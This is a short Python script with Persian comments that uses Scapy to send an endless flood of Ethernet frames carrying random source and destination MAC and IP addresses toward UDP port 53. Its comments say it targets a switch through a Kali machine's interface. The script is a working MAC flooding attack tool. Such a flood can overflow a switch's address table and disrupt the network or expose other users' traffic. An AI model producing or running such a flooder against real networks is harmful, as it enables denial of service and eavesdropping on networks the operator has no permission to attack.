from scapy.all import *
import random

# اینترفیس شبکه که به سوییچ وصله
iface = "eth1"   # اگه کالی‌ات روی eth0 یا wlan0 هست، همینجا تغییر بده

print("[*] Flooding started on interface:", iface)

# لوپ بینهایت برای فرستادن پکت‌ها
while True:
    src_mac = RandMAC()    # مک رندوم مبدا
    dst_mac = RandMAC()    # مک رندوم مقصد
    src_ip  = RandIP()     # آی‌پی رندوم مبدا
    dst_ip  = RandIP()     # آی‌پی رندوم مقصد

    ether = Ether(src=src_mac, dst=dst_mac)
    ip    = IP(src=src_ip, dst=dst_ip)
    udp   = UDP(sport=random.randint(1024,65535), dport=53)

    pkt = ether / ip / udp
    sendp(pkt, iface=iface, verbose=False)